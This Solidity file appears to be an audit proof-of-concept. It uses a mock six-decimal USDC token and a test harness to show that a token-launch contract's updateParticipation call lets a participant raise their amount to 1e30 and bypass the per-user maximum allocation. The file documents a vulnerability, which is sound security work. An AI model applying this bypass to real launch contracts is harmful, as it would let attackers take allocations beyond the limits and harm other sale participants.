// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Types.sol";

contract SixDecimalsToken_231_L00_r1 {
    string public name = "USDC";
    string public symbol = "USDC";
    uint8 public decimals = 6;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 a = allowance[from][msg.sender];
        if (a != type(uint256).max) {
            allowance[from][msg.sender] = a - amount;
        }
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract Exploit_231_L00_r1 is ExhibitHarness {
    SixDecimalsToken_231_L00_r1 internal usdc;
    bytes32 internal constant GROUP_ID = "usdc-group";
    bytes32 internal constant PREV_ID = "prev-part";
    bytes32 internal constant NEW_ID = "new-part";
    bytes32 internal constant USER_ID = "attacker-user";
    address internal attacker;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        uint256 pk = 0xA11CE;
        attacker = vm.addr(pk);

        usdc = new SixDecimalsToken_231_L00_r1();
        _measureToken(address(usdc));
        _attacker(attacker);
        _protocol(address(launch));

        _setupGroup();
        _fundAttacker();
        _participate();
        _updateToHuge();
        _assertBypass();
    }

    function _setupGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e6, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 1_000_000e18,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP_ID, address(usdc), cfg, settings);
    }

    function _fundAttacker() private {
        usdc.mint(attacker, 2e18);
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: PREV_ID,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 1000e18,
            currency: address(usdc),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        usdc.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateToHuge() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            prevLaunchParticipationId: PREV_ID,
            newLaunchParticipationId: NEW_ID,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 1e30,
            currency: address(usdc),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        launch.updateParticipation(req, sig);
    }

    function _assertBypass() private {
        ParticipationInfo memory info = launch.getParticipationInfo(NEW_ID);
        LaunchGroupSettings memory settings = launch.getLaunchGroupSettings(GROUP_ID);
        assertGt(info.tokenAmount, settings.maxTokenAmountPerUser, "maxTokenAmountPerUser not bypassed");
    }
}
